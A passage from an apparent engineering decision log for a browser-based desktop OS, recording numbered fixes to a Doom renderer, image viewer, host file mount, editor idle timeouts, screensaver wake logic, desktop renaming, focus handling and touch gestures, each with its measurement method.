    band's mean in opposite directions, so while the horizon was at the middle of the FRAME (466)
    the luminance average over rows 100-140 came out at the same rounded 36 with the adjustment and
    without it -- that band straddled the eye line and the arms cancelled. With the horizon at 84 it
    moves by one, which is an accident of which surfaces those rows now show and not a reading about
    contrast. A symmetric change is invisible to a mean, however large it is per pixel.
    **Measured** 2026-12-17 on the reference machine by `node --experimental-loader
    ./bench/m20-verbs/loader.mjs bench/m37-doom/assets.mjs`: 420 columns darker and 1,312 brighter
    of E1M1's first frame. `--control no-fake-contrast` takes both to 0 and the frame's palette
    entries from 114 to 116.
466. **The status bar covering the bottom 32 rows of a 200-row frame is a stated cost; the horizon
    staying at row 100 was not part of it, and left the view biased a sixth of its height upward.**
    `R_ExecuteSetViewSize` sets `centery = viewheight / 2`, and the viewheight a reader of this port
    has is 168 -- `src/bin/doom.mjs` draws all 200 rows and `drawStatusBar` paints over the bottom
    32 -- so the eye line belongs on row 84. At 100 it sat 16 rows below the middle of what the
    reader is shown: 100 rows of world above the horizon against 68 below it, more ceiling than
    floor, the floor at the player's feet drawn only into rows the bar then covers, and a frame that
    reads as though the player were looking up.
    **The decision it hid behind is unchanged.** The frame is still `H` rows, the bar is still
    painted over the bottom `H - VIEW_H` of them, and those rows are still drawn -- which is what
    keeps every pixel of the frame written for a probe that renders with no player. What moved is
    only which row the projection is centred on.
    **`VIEW_H` is the one definition and `ST_Y` is derived from it**, because the horizon and the
    bar must name the same boundary: a bar starting anywhere else would put the eye line off the
    middle of the visible rows again, and the two were separate numbers that happened to agree.
    `HALF_H` stays for what is about the FRAME -- §17's menu centres its text on a 200-row screen,
    whatever the horizon does.
    **The sky moves with the horizon.** `dc_texturemid = skytexturemid` is 100 and the column is
    walked as `frac = dc_texturemid + (y - centery) * step`, so the sky's own row 100 sits on the
    eye line. Written as the raw screen row, which is what this did, it is right only while
    `centery` is 100 -- a constant that was never derived, and whose error is invisible until the
    horizon moves.
    **Measured** 2026-12-17 on the reference machine by `node --experimental-loader
    ./bench/m20-verbs/loader.mjs bench/m37-doom/assets.mjs`: the nearest floor-plane row of E1M1's
    first frame is 86 against a visible middle of 84, and 102 before -- read off the painted picture
    rather than off the constant, since a floor plane cannot paint at or above the eye line and a
    ceiling plane cannot paint at or below it. `--control horizon-at-the-middle-of-the-frame` is
    that world and moves both rows by exactly 16, with every coverage reading holding.
467. **A seg that marks a visplane and does not then clip its own column leaves every seg behind
    it marking from the same stale row, and the plane pass -- which runs after every wall -- paints
    those spans over the walls.** `R_RenderSegLoop`'s two-sided arm ends `else if (markceiling)
    ceilingclip[rw_x] = yl - 1;` and `else if (markfloor) floorclip[rw_x] = yh + 1;`, and
    `src/bin/doom.mjs` advanced the clip only where the BACK sector's own ceiling or floor happened
    to land inside the opening -- false in exactly the case those two `else`s are for. The last
    plane created wins a column, so the FARTHEST sector's ceiling covered the nearest walls: a
    water flat hanging in a doorway two rooms away, and a room's whole ceiling drawn over the
    shelves in front of it, both reported by a reader looking at the screen.
    **The frame stays FULL, which is why nothing caught it.** `unwrittenPixels` is 0 in that world
    and so are `planeSpanClobbers` and `missingFlats`; `wallPixels + planePixels` clears its floor
    because the overwritten pixels are counted twice, once by each pass. `planeOverwrites` is the
    reading that can see it and is counted at the WRITE, never at the top of the plane loop -- a row
    the pass skips paints nothing and so overwrites nothing.
    **Three ranges, meeting exactly, is the invariant underneath.** `yl` ceils and `yh` floors
    (`r_segs.c:615-630`), which is what makes the ceiling span `[ceilingclip + 1, yl - 1]`, the wall
    `[yl, yh]` and the floor span `[yh + 1, floorclip - 1]` tile the column with no row owned twice
    and none owned by nobody. Rounding BOTH ends leaves rows nobody owns -- measured, and only
    that, since the spans are derived from `cTop - 1` and `cBot + 1` and no rounding can put one on
    top of the wall. Marking the floor from `cBot` rather than `cBot + 1` is the other half and the
    other direction: a one-pixel band of flat along the foot of every wall.
    **`markceiling`/`markfloor` are not "does the plane exist".** A two-sided line between two
    sectors whose ceilings agree in height, flat and light reveals nothing, and vanilla marks
    nothing; before the rounding was fixed, marking it anyway closed the clip over a row the span
    did not cover and cost E2M2's start 21 pixels. Once the ranges tile it costs only visplanes,
    which is the honest statement of what the test buys and is why its control reads the plane
    COUNT.
    **Measured** 2026-12-17 on the reference machine by `node --experimental-loader
    ./bench/m20-verbs/loader.mjs bench/m37-doom/assets.mjs`: `planeOverwrites` 0 and
    `tileOverwrites` 0, with the 288-frame sweep over all 36 maps reporting 0 holes and 0
    overwrites. Four controls in that file, each declaring the subset it moves and each quoted as
    that command prints it: `stale-ceiling-clip` takes `planeOverwrites` to 8,375 of 46,172 plane
    pixels on E1M1's first frame while `unwrittenPixels` and both E2M2 readings HOLD;
    `floor-span-on-the-wall-row` takes it to 1,131 and `tileOverwrites` to 6,760;
    `round-both-ends` takes `tileHoles` to 3 with every overwrite reading holding; and
    `mark-without-revealing` moves 128 visplanes to 129 and not one pixel of the frame.
    **The figures move with the rest of the renderer and are quoted from the shipped controls for
    that reason.** An earlier draft of this entry carried 35,992 of 55,096 plane pixels over eight
    headings, and 81,823 on E1M2 -- true of the tree at the time, taken with a scratch harness, and
    reproducible by no command in this repository once 466 moved the horizon. A normative figure
    whose own cited harness contradicts it is the error this file records fixing once already.

468. **A viewer that renders a file by writing its bytes into a data object puts that object's
    ceiling in front of every file it will ever open, and nothing anywhere states the number.**
    `img`'s `-f` built a `DOBJ_*` object from the file's bytes so that one renderer -- `show` --
    served a drop, a paste and a file alike. One renderer for three gestures is right; routing the
    FILE through an object to get it is not. `DOBJ_MAX_BYTES` is 1,048,576 B, so a reader's
    1,435,534 B screenshot answered `dataobj_set: EFBIG` with the file already read whole and
    `createImageBitmap` never called. Reported by a reader with a photograph of the window.
    **Nothing in the product carried the figure.** It is a clipboard and drag-payload bound
    (constraint 241), the thumbnail path's own ceiling is `THUMB_SOURCE_MAX` at 4,194,304 B and
    accepted the same file, and `hostFileMax(64 MiB)` is 8 MiB so the drop that staged it was
    nowhere near a limit. A reader meets a window that refuses a file the file manager has already
    drawn a thumbnail of.
    **The fix is that a file is not a data object.** `showBytes` is the picture and takes bytes;
    `show` is the object's half and resolves a format from an fd. `openFile` reads the bytes and
    calls `showBytes`, so the only ceilings a file meets are the decoder's and the surface's.
    **Measured** 2026-12-18 by `python3 bench/img-formats/bigfile.py`, three noise PNGs sized
    either side of the object ceiling, each opened through both routes at a real window: 630,890 B,
    1,049,264 B and 1,436,706 B all draw. `--control object-round-trip` is the tree as it shipped
    and refuses the two above the ceiling on BOTH routes while the one below still draws -- which
    is what says the reading is the SIZE and not the program.

469. **A file dragged in from the reader's own computer arrives as a path and nothing else, so a
    window that takes only image formats refuses every screenshot anyone ever drops on it, at every
    size.** `HostFiles.deliver` stages the bytes under `/tmp/.upload/<seq>/` and `DataMgr.hostDrop`
    offers `DOBJ_PATHS` alone (`src/kernel/hostfiles.mjs`), which is correct -- the kernel has
    staged a file, not decoded a picture. `img` answered `no image here -- it offers paths
    (ENOTSUP)` and drew the refusal, so the gesture looked handled and the account named a format
    the reader had never heard of.
    **This is not constraint 247 being given back.** 247 forbids a window RENDERING a filename as a
    picture, and a `DOBJ_TEXT`-only drop is still refused by name. Opening the file a path names is
    resolution.
    **Three tests, and two of them were learned by being wrong.** Exactly ONE path, because a
    window shows one picture and a reader who dragged four files and was shown one has been told
    nothing about the other three. The path must name a format `TAKES` holds: without that,
    `xclip`'s copy of `/usr/share/readme.txt` -- which offers text AND paths -- was resolved,
    1,168 bytes of prose were handed to `createImageBitmap`, and a TEXT icon was drawn reading
    "The source image could not be decoded". Nothing threw; `m10`'s `the image view refused it as
    ENOTSUP` is what caught it. And the resolution must return the same ROW every other branch
    returns: an errno there is a number, and `WEV_DROP`'s handler writing the drop point onto it
    threw `Cannot create property 'at' on number '-22'`, faulting the process and taking its window
    -- a refusal arriving as a HANG, found only under `--control object-round-trip`, the one world
    where a file refuses.
    **`TAKES_MASK` is not the gate and a control pointed at it verifies nothing.** The mask decides
    the colour of the hover frame on a `WEV_DRAG_ENTER`, and a host-file drop raises no enter at
    all -- `src/kernel/dataobj.mjs` is the only raiser of one, for an in-OS drag. A control on the
    mask was written first and under-reached: every size still drew.
    **Measured** 2026-12-18 by `python3 bench/img-formats/bigfile.py`, which drops each fixture on
    a real `img` window through `host-files` and then opens the staged path. `--control
    no-path-drop` is the tree as it shipped: all three sizes refused on the drop route, all three
    still drawing through `-f`, and that asymmetry is what separates this from 468.
470. **A row created after boot has no provider path, so its bytes stay in the volume — and
    inventing one is right for a mount whose mapping is arithmetic and wrong for one whose mapping
    is a curated manifest.** `pathFor` in `src/kernel/providerfs.mjs` is a MOUNT declaring which it
    is, and `#add` is the one place a new row's path is decided.
    **Why `/usr` must keep answering null.** `USR_ENTRIES` is hand-written, so a derived path there
    names a file `scripts/publish.py` never ships and `provider_rows` refuses — the save 403s at the
    next close, having looked like it worked. `every-mount-derives` in `bench/hostfs/control.sh`
    is that world, and it is the fix a careless reading makes.
    **Why a host mount can derive one.** `/mnt/host/notes/a.md` is `notes/a.md` under the
    served
    root and can be nothing else, so a file created a moment ago is as writable as one read at
    mount. That — and not a default — is what closed the gap a reader hit when three documents they
    authored on `~/Desktop` stayed in the browser profile.
    **Structure is refused rather than allowed to diverge.** A host unlink or rename answers EPERM:
    removing the row would leave the file on the host disk for the next mount to bring back, which
    is a delete that undoes itself. A visible refusal beats a silent divergence.
    **Containment replaces the allowlist, and it is load-bearing here in a way it was not for 463.**
    Edit mode writes only `path:` rows, so no spelling of `..` is reachable; a host mount writes
    anything under a directory a reader named, so every endpoint re-derives `realpath` after
    decoding. The case membership gave away free is a symlink inside the directory pointing out
    of it, refused on read and on write and absent from the listing.
    **Measured.** `bench/hostfs/probe.mjs` is 19 clauses under plain Node with three mutated-module
    worlds; `bench/hostfs/drive.py` is the browser half, where `echo > /mnt/host/fresh.md` at a real
    prompt put a file that did not exist on the host disk with exactly those bytes, and
    `--control no-host-dir` leaves the desktop up, the mount absent and the disk untouched. The
    published bundle answers 404 to `/host/`, `/host/tree` and a `PUT`, asserted standing by
    `noHostMountIsPublished` in `bench/m30-endpoint/probe.py`.
471. **A windowed program's deadline bounds IDLE TIME, and `src/bin/editor.mjs` measured it from the
    program's start.** Constraint 239 decided this for `term` and the editor broke it again, in the
    worst window in this shell to break it in: the reader's report was "Editor closes unexpectedly
    after a while", and the while was `CEILING_MS`, 120,000 ms of **wall clock since `t0`**, reset by
    nothing. A document open for two minutes closed itself while it was being typed into, taking
    whatever had not been saved with it.
    **It is silent by construction, which is why the report said "unexpectedly".** The loop names
    every exit in `account.why` and `env.std.say` writes it to **stdout**, and a windowed program
    spawned from the shell has no terminal a reader is looking at. Nothing is refused, nothing
    throws, and the frame is gone — the shape CLAUDE.md's "a live-looking button that silently does
    nothing is the defect" warns about, arriving as a control that silently *stops existing*.
    **The fix is `term`'s, taken verbatim rather than designed again**: the deadline is measured from
    `lastWake`, every poll with `nready > 0` resets it, the default is thirty minutes of silence, and
    `--ceiling` overrides it with constraint 173's refusal rather than `Number(x) || default`.
    `lastWake` is set AFTER the window, the surface and `/dev/advance`, which is 239's second
    paragraph: setup is the editor starting and not the editor idling. `t0` stays and is a different
    reading — the whole lifetime, consumed only by `account.ms`.
    **Both edges are checked, because one of them is not a check.** "It survives being used" also
    describes a deadline that was deleted, so `bench/editor-ceiling/probe.mjs` asserts the idle arm
    too: nothing touches it and it closes naming its own deadline, with `wakes: 0` proving the
    silence. The busy arm drives 20 keys past a 200 ms deadline and asserts the program lived
    several deadlines. `--control from-the-start` is the world that shipped and
    `--control never-wakes` the same defect reached by not resetting the clock it counted; both close
    the editor at poll 5 with 5 of 20 keys delivered, and each is scored on the clauses it declared.
    **And the symptom is observed in a real browser, because a double cannot have one.** The defect's
    whole reading is a window disappearing, so `bench/editor-ceiling/drive.py` opens the editor at a
    real prompt with `--ceiling 4000` — the program's own flag, so the rig changes an operand and not
    a code path — types ten keys across 12.1 s, **3.0 deadlines**, and finds the window still there;
    then holds 7.0 s of silence and finds it gone. `--control from-the-start` serves the shipped
    expression from memory and the same ten keys leave `open=False`: the reported defect, reproduced.
    The quiet phase dispatches NOTHING, pointer included — a hover reaches a window's ring whether or
    not `noteInput` counts it as a reader (457), so a rig that nudged the mouse while waiting would
    reset the clock it is waiting on, which is 456's mistake one program along.
    **The arithmetic is deliberately not the subject.** `now - X > ceiling` is correct for either
    reading of `X`, so a clause over an extracted pure predicate would assert its own copy of the
    bug's absence and pass over the program that shipped. The probe drives the real loop against the
    real clock for that reason.
    **All six were then fixed, and the audit became a gate rather than a grep.** This entry first
    stated the audit as two `grep` commands, and **the stated pattern was wrong**: it named five
    programs as still broken and its own metric returned only two of them, because `paint`, `img` and
    `pdfview` compare against the uppercase constant where the others compare a lowercase variable.
    An audit a reader runs by hand, with a pattern that can be wrong, is how the next one is missed —
    so `scripts/check_ceilings.py` now asks the three questions over every program that calls
    `win_create`, with the windowed set DERIVED and never listed. It caught two real misses in the
    very change that introduced it: `files` had its test converted and its 300,000 ms default left
    standing, and `doom`'s correct deadline was reported as absent because it hoists
    `const now = performance.now()` and the pattern demanded the call. Its own mutant 3 then found a
    third: the detector accepted `let lastWake = performance.now()` as the reset, so a program that
    initialises the clock and never moves it again — `--control never-wakes`' world exactly — passed.
    **One default, in `src/abi.mjs`.** `IDLE_CEILING_MS` is 1,800,000 ms, `term`'s figure and the one
    value in the old set a reader demonstrably could not reach. Thirteen constants across `src/bin/`
    and four more in `src/views/` with six distinct values were thirteen chances to pick a number a
    reader meets; `desktop` keeps an hour with its reason in its own docstring, and that exemption is
    DATA with a reason beside it, because an exemption without one cannot be told from an oversight —
    which is how five of these survived.
    **`std.OPENS_FILES` is deliberately left passing no ceiling.** That was the defect's delivery
    route — a double-clicked `.png` took `img`'s own 300,000 ms — and the fix is the shared default
    being long, not every association spelling a number. An argv that carried one would be the
    thirteen constants again, one layer out.
    **Three programs stay on `t0`, each excused in `EXEMPT` with what makes it correct.**
    `src/bin/fbtest.mjs` answers neither `WEV_CLOSE` nor `WEV_DESTROYED`, so its ceiling is its ONLY
    exit and an idle clock would make it unkillable — the honest fix there is close handling, not a
    clock, and it is not done. `src/bin/winopen.mjs` is a fixture whose ceiling IS the measurement's
    duration. `src/bin/screensaver.mjs`' deadline is opt-in and off by default, and the idle clock it
    acts on is the kernel's `/proc/idle`, never its own (456).
    **Two things in the harness came out of this change, and neither is about ceilings.**
    `landing` was BROKEN at HEAD and had been measuring NOTHING: `src/doc/debugfs.txt` put three
    table captions and twelve lines of prose at column 2, where `_DOC_KEY_ROW` requires a
    `LABEL  gloss` row, so the check refused before testing anything — including its own
    "every staged program is given the live ceiling" clause, which is the one that covers this entry.
    The prose is at column 0 everywhere else on that page; de-indenting it let the check run, and it
    passes at 27 expectations. **A check that cannot run is not a check, and this one could not run
    while the thing it guards was being changed.**
    **And the per-page sentinel was not unique, which made the clause order-dependent.**
    `scripts/checks/landing.py` derives each help page's wait sentinel from its own LAST NON-BLANK
    LINE and waits for it in the terminal's accumulated text, which is never cleared between pages —
    so two pages ending in the same line means one page's output satisfies the other's wait and that
    page is never read at all. Giving four pages an identical closing sentence made two consecutive
    runs report `{pdfview, paint}` and then `{pdfview}` **with no tree change in between**, which is
    the signature. `_landing_docs` now REFUSES a shared tail and names both pages, shown able to fire
    and shown quiet on a clean tree; every page in `src/doc/` ends in a distinct line.

472. **A screen saver dismissed by "a reader did something" is dismissed by a mouse nudged on a
    desk, so the kernel publishes WHAT they did and not only THAT they did.** `/proc/idle` carried
    `idlems` and `inputs`; `inputs` counts every record `WinMgr.feed` believed, a real pointer
    movement included, and `src/bin/screensaver.mjs` compared two readings of it to decide a reader
    had come back. The third field `keys` is the `EV_KEY`-class subset — a key going DOWN and a
    mouse button going DOWN — and the saver compares readings of that instead. **The kind is
    Linux's and not invented:** `input-event-codes.h` gives a key and a mouse button one event
    type, `EV_KEY`, with `KEY_*` and `BTN_LEFT` as codes inside it, so "a key press or a mouse
    button press" is one question there and is one question here; a wheel is `EV_REL`'s
    `REL_WHEEL` and is excluded, being reachable without a hand on anything. **A release is
    `EV_KEY` too, with value 0, and is excluded for a measured reason** — the release of the
    keystroke that was a reader's LAST act arrives at the kernel some tens of milliseconds after
    the blank it provoked (the `-n` case in that program's `blank`), so counting it makes the saver
    dismiss itself. **The two counts are a subset relation and the predicate is `#readerPressed` in
    `src/kernel/wins.mjs`, beside `#readerMoved` and not merged with it:** whether a PERSON is
    there and whether they have just ARRIVED are different questions over one record, and
    `#readerMoved` deliberately lets a suppressed key and an unwanted release through (constraint
    460).
    **And the saver ignores a reader for one second after blanking, which is a second guard and not
    the same guard.** `SAVER_WAKE_AFTER_S` in `src/abi.mjs`; the blank is itself an event, and
    `#readerMoved` closes only the stationary-pointer half of what a full-screen window arriving
    under a hand provokes (constraint 457). A press inside the grace is FORGOTTEN and not queued —
    the mark is re-read for as long as the grace lasts — because a queued press makes the grace a
    DELAY, and a saver that comes down one second after a key reads as slow where one that waits
    reads as patient. Zero is legal and means no grace.
    **Measured.** `bench/m38-screensaver/timings.mjs` drives the real `run()` under plain Node with
    an injected `performance.now`, so both edges of the grace and a twenty-second timeout are
    reachable in microseconds; `--control wake-on-any-input` is the tree before `keys` existed and
    a mouse moved across a blanked screen takes it down there, `--control no-wake-grace` and
    `--control grace-queues-the-press` are the two halves of the grace, each declaring the clause
    subset it moves. The kernel half is `bench/m38-screensaver/probe.mjs`, where
    `--control every-input-is-a-press` and `--control a-move-is-a-press` break the predicate's two
    branches separately — **neither half alone is caught by an inequality over the counts**, which
    is how the first version of that clause came to hold under both controls aimed at it.

473. **A program is not a feature until the product spawns it, and nothing in this tree asserted
    that.** M38 wrote `/usr/bin/screensaver`, proved it over an injected clock, drove it in a second
    engine with real trusted keys, documented it in two help pages, gave it a setting with a codec
    and a control-panel page, and shipped it as a milestone marked done. `www/shell.mjs`'s
    `PROGRAMS` had no row for it. `www/m38.html` spawns the saver itself, which is how every one of
    that page's clauses was green, and the landing page staged `desktop`, `deskicons` and `term` —
    so the BARE URL, which is the product, ran no screen saver at all. A reader who set the timeout
    to twenty seconds and waited got nothing, at any timeout, for ever, with nothing raised in the
    console, the kernel's notes or any account. The timings were a setting nothing read.
    **Reported by a reader, as "when i set timer to 20 sec does not go to sleep after 20 sec".**
    Every mechanism under it was correct and none of it ran: the panel spawned the setter, the
    setter wrote `~/.config/screensaver` and walked `/proc` raising `SIGUSR1`, the panel re-read the
    file and drew the new figure. There was no process to signal.
    **The fix is `DESKTOP_PROGRAMS` in `www/shell.mjs`, passed by `www/index.html`.** It is separate
    from `stageDesktop`'s own `programs = ["term"]` default on purpose: the landing page was that
    default's ONLY caller, so "what the product stages" and "what a caller that says nothing gets"
    were one list by accident, and `www/m29.html` still relies on the default — widening it would
    put a saver on a proof page whose measurement never asked for one. `windows: 0` on the row for a
    THIRD reason, which is neither the dock's nor the desktop's: a saver holds NO WINDOW while
    nothing is blanked (456), so there is no frame to wait for at any point and a `windows: 1` would
    hang every boot for `STAGE_WAIT_MS` and then throw.
    **`src/bin/desktop.mjs`'s decision to give it no start-menu row is separate and still correct.**
    A menu row must promise a window on a click and a saver cannot. Being unlistable as an
    application and being unrunnable as a daemon are different claims, and the comment there answers
    only the first — which is what let the second go unnoticed beside it.
    **Measured.** `every program the product stages is running, the screen saver included` in
    `scripts/checks/landing.py`, read off `report.pids` and not off the list, with
    `--negative saver-unstaged` the world as it shipped: it moves exactly that one clause and leaves
    27 intact, because a saver that never runs is invisible to every other reading of the page. The
    required set is `LANDING_DAEMONS`, the harness's own copy for `PREFLIGHT_ROWS`' reason — the
    first form of the clause read `DESKTOP_PROGRAMS` and compared it to the pids that list produced,
    so the control moved the reading and the expectation together and the clause HELD over the very
    world it was written for. The blanking itself is `bench/m38-screensaver/product.py`, which sits
    still in front of the bare URL and waits: observed at 21.5 s from navigation with a 1.7 s boot,
    which is 20 s of KERNEL uptime and not 20 s of this rig's. On a fresh load no input has ever
    arrived, so `lastInputAt === 0` and `idleMs()` answers `K.now()` — the first blank is therefore
    timed from kernel start, and a rig whose clock starts after the boot reads it as a second early
    (18.8 s, measured, and scored red by a floor that was the one thing wrong).

474. **A rename field bounded by `DLT_ELLIPSIS` is bounded by nothing, so the name a reader is
    typing is drawn outside its own box — and on the desktop the box is ten characters wide.**
    `renameField` in `src/bin/files.mjs` is the one place a cell view's field is drawn, and
    `tailTo` beside it is the bound the renderer does not supply.
    **The gestures were never the gap.** F2 over a selected desktop icon, the Rename row on the
    icon's own context menu, the draft, `rename(2)` and the re-list all worked: measured on the bare
    URL, renaming `probe-rename.txt` moved the inode and `ls ~/Desktop` showed the new name. What a
    reader could not do was read what they were typing. So "can a file be renamed from the desktop"
    had a true answer and a useless one, which is why the clauses are split between the field and
    the filesystem.
    **Why the box has to leave its cell.** `DESKTOP_VIEW.cellW` is 80 px, so a desktop cell's label
    box is 76 and `monoFit` puts ten mono characters in it — short of every name this desktop ships.
    Windows 7 widens the box past the icon and `renameField` does the same, centred on the cell and
    then pushed inside the viewport, so a field at lane 0 is pushed inside the left edge rather than
    losing the start of the name. That is why it is an overlay: a box wider than its cell is painted
    over by the next cell in `paint`'s own loop, and its ops are built before that loop so the
    `DL_MAX_OPS` reservation counts them instead of guessing.
    **The viewport and not the surface, and the overlay is what made that a question.** Drawn inside
    `paint`'s loop the field vanished with its row; lifted out of it, it is drawn for `editing.row`
    whatever the scroll, so it needs the loop's own visibility test — `inView`, one definition
    shared with `order`. Nothing cancels a rename on a scroll: `relist`, `stepView`, `openPath` and
    `openSearch` cancel, and `relist`'s own comment names the defect as "a box floating over a
    different file". In `FLOW_COLUMNS` the scroll is the x axis, so a cell scrolled off the left has
    a negative `x` and a clamp into the surface pins the box at the edge over whatever lane is there
    now — the same defect reached by a wheel instead of by a change of view, and the field goes on
    taking keys for a file nobody can see. Found by a critic and not by a run, which is why
    `--control field-ignores-the-viewport` exists.
    **Two clauses and not one, which the controls settled rather than the design.** "The whole name
    is in the field" and "the glyphs fit the plate" are independent: narrowing the box with `tailTo`
    in place cuts the name and keeps the fit; dropping `tailTo` keeps the name and loses the fit.
    The world that shipped passed the first of them. A single clause over both would have been green
    in one of the two defects.
    **Measured.** `bench/desktop-rename/probe.py` drives the bare URL at 1400x980 / dpr 2 in
    Chrome headless — a real press to select, a real F2, real keys, a real Enter — and reads the
    field off the desktop's own surface rather than a screenshot, because `labelPoints` in
    `www/deskgrid.mjs` excludes every `DLT_MONO` run and an open field is one. 10 clauses green;
    `--control as-it-shipped` moves 3, `--control field-in-the-cell` 2, `--control no-caret` 1 and
    `--control field-ignores-the-viewport` 1, each exactly its declared subset. The scroll phase's
    premise is itself a clause — a companion icon read off the drawing, present before the wheel and
    absent after — because the first spelling asserted `scrollMaxFor`'s computed figure, which
    answers 242 over a desktop no wheel ever moved. Constraint 355 is the renderer-side defect this
    works around and does not close.

475. **The shell's popup destroys the element holding the keyboard, so every verb a context menu
    runs lands in a window that can no longer be typed into.** `WinHost.focusWindow` is the one
    route back, and `openContextMenu`'s `onClosed` hook the one caller.
    **The gesture a reader makes was the broken one.** F2 over a selected desktop icon renamed a
    file end to end; right-click then Rename opened the same field and it took no keys at all.
    The difference is which element has focus: the press that selects an icon focuses the
    desktop's canvas, and a row's own click focuses a `<button>` that `closePopup` then removes
    when it empties the popup element — leaving `document.activeElement` as `<body>`, which is
    no window. Measured on the bare URL at 1400x980 / dpr 2: `CANVAS.surface` after the right
    press, `BODY.live` after the Rename row, and typing changed nothing the desktop drew.
    **Only the click path loses it, and that is the reading that located the defect.**
    `openContextMenu` focuses nothing when it opens — the start menu's `first.focus()` has no
    counterpart there — so while a menu is up the keyboard is still on the window the press came
    from and Esc takes nothing away. Measured in the unrepaired world with the hand-back
    deleted: after Esc the keyboard is still the desktop's own canvas, at `handBacks: 0` and
    with the surface not replaced, which rules out a repaint restoring it incidentally. So the
    hook is load-bearing on one path and idempotent on the other.
    **The hook and not the row's `onClick`.** A dismissal and a choice are two ways out of one
    popup, and a hand-back written into the click alone is a second call site that has to stay
    in step with however the popup comes down next. `onClosed` runs at the end of `closePopup`
    for every path, and the opener is what decides what it means — a test on `was.kind` inside
    `closePopup` would put the knowledge in the wrong half. It cannot be `onDismiss`: a row sets
    `answered` before closing, so the click path skips that hook entirely.
    **The natural element is `entry.surface` and never the role**, which is `#clientPointAt`'s
    rule: a `WROLE_DESKTOP` window is surfaced, so the canvas is right for it and the terminal's
    `pre` for a text window, and those are the same two `#create` and `#surface` already pass.
    **Measured.** `bench/desktop-rename/probe.py` drives both routes — F2 and the menu — on one
    load, and reads where the keyboard is by identity against the desktop entry's own
    `surface.el`, never by tag name: several windows are surfaced, so `activeElement.tagName ===
    'CANVAS'` is satisfied by the keyboard sitting on the wrong one. 16 clauses green;
    `--control no-hand-back` moves three and holds two, and the two it holds carry the argument
    — the field still opens and draws correctly, and a dismissal still costs nothing. Constraint
    471 is the drawing defect on the same field, found first and on the other route.

476. **A launcher's name is its `Name` key, so renaming the file renames nothing a reader can see —
    and renaming it to anything without `.desktop` stops it being a launcher at all.**
    `renameEntry` in `src/bin/files.mjs` rewrites the key and leaves the filename alone;
    `withDesktopEntryName` in `src/libos/std.mjs` is the one transform, and
    `desktopEntryNameFault` beside it the one validator.
    **Both halves of the complaint are one defect.** A reader renaming `Doom` from the desktop was
    shown `doom.desktop` in the field — the extension this system hides everywhere else — and
    typing `Doom II` over it produced a file called `Doom II`, which `parseDesktopEntry` never sees
    again: the row falls back to its filename, the icon to the generic page, and a double-click
    opens nothing, `OPENS_FILES` having no `.desktop` row. In their words, it "changes the file
    format".
    **The measurement chose the mechanism and there was only ever one candidate.** `buildRows`
    draws a `.desktop` row from `entry.name`, so renaming the FILE would leave the icon's text
    unchanged — a rename that appears to do nothing. Editing `Name` is therefore not a preference
    for freedesktop's model over Windows', it is the only edit with a visible effect.
    GNOME Files does the same thing for the same reason.
    **`row.argv` is the discriminator and never the suffix.** It is non-null exactly when
    `parseDesktopEntry` returned an entry this window drew a label from, so an unparseable or
    `Hidden` `.desktop` keeps its filename on the row AND in the field — one file described one way
    in both places. A test on `.desktop` would open a field on the `Name` of a file whose `Name`
    the row is not showing.
    **One line is edited and the rest is copied.** A writer that regenerated the file from
    `parseDesktopEntry`'s `fields` would drop `Comment`, `Categories`, `StartupNotify` and every
    `Name[xx]`, because the parser keeps only the four keys a menu needs — so the file would come
    back smaller than the reader left it. Localized names are left alone: `Name[de]` is a different
    key, and the honest consequence is that a localized session would still show the old name.
    `O_TRUNC` is not optional — a shorter name leaves the tail of the old file behind, which for the
    last key in a group is a second `Exec` the parser would read.
    **Measured.** `bench/desktop-rename/probe.py` builds its own launcher, renames it at the bare
    URL and then runs it: the field carries `Probe App` and not the filename, `ls` still shows
    `probe-app.desktop`, the file's own bytes carry the new `Name` with `Exec` and `Type` intact,
    and a double-click opens a window. 20 clauses green. `--control rename-moves-the-file` is the
    world that shipped and moves four of them — and the drawn label is not one, which is why this
    reached a reader: a renamed filename is drawn as that filename, which is the very text the
    reader typed, so the desktop looks correct in both worlds.

477. **An author `display` beats the UA stylesheet's `[hidden] { display: none }`, so `el.hidden`
    hid nothing and a minimized window went on swallowing every press aimed through it.**
    `src/wm/window.mjs`'s `apply()` marks a `WST_MIN` frame by setting `el.hidden` and does nothing
    else; `src/wm/aero.mjs`'s `.aero-desktop .window` rule carries `display: block`. An author
    declaration of `display` wins over the UA sheet whatever the specificity, so the attribute was
    inert on the one element it mattered most on: the frame kept a live border box, stayed DRAWN,
    and `document.elementFromPoint` at its middle kept answering its own canvas.
    **On a phone that is the entire product.** `screenMustFill` maximizes every window to the work
    area (constraint 372), so ONE minimized window covers the whole desktop — and the reader's
    report was "can't double click to open anything, only long press works", which is exactly the
    shape: the long press is `wireLongPress`'s, on page-side chrome the dead frame does not cover,
    so the shell looked alive while every icon under it was unreachable.
    **The same file already guarded four other elements against this and `.window` was the miss.**
    `.title-box[hidden]`, `.snap-preview[hidden]`, `.band-chev[hidden]` and `.shell-popup[hidden]`
    each carry an explicit `display: none`, and the `.title-box` one carries the reasoning in as
    many words. The fix is the fifth rule, not a new mechanism.
    **NOT `visibility` AND NOT `opacity`.** Visibility leaves the box in the layout; opacity does
    not take an element out of hit testing at all, which is the trap `bench/m35-touch/probe.py`'s
    `CLIENT_CORNER` already records for the 1x1 keyboard helper. Only `display: none` takes a frame
    out of both, which is what the attribute already means everywhere else in that sheet.
    **Measured.** `{state: 1, hiddenAttr: true, display: "block", rect: {x: 176, y: 40, w: 390,
    h: 804}}` for a minimized terminal on a 390x844 phone, against a bare `[hidden]` div's computed
    `none` in the same document. Driving every desktop icon before and after: 5 of 9 opened
    something, 9 of 9 after, and every one of the nine opens the program its label names.
    `bench/m35-touch/probe.py`'s `a minimized window takes no press` is the clause, scored off the
    HIT TEST and not off the computed style — `display: none` is one way to be out of the way and a
    moved box is another — and `--control minimized-stays-hit` is the world that shipped.

478. **A double tap's distance is not a drag threshold, and taking one number for both put the
    gesture out of a hand's reach.** `src/wm/touch.mjs`'s `TapCounter` used `SLOP_PX`, 8 CSS px, on
    the written claim that "Android's own double-tap slop is its touch slop —
    `DOUBLE_TAP_TOUCH_SLOP = TOUCH_SLOP`". That constant is real and is the wrong one: it bounds how
    far the SECOND TAP ITSELF may wander, not how far the second tap may land from the first.
    Android answers the second question with `DOUBLE_TAP_SLOP = 100` dips
    (`ViewConfiguration.java:214`, against `TOUCH_SLOP = 8` at `:181`), published as
    `getScaledDoubleTapSlop()` — "Distance in pixels between the first touch and second touch to
    still be considered a double tap" — beside `getScaledTouchSlop()`, "Distance in pixels a touch
    can wander before we think the user is scrolling".
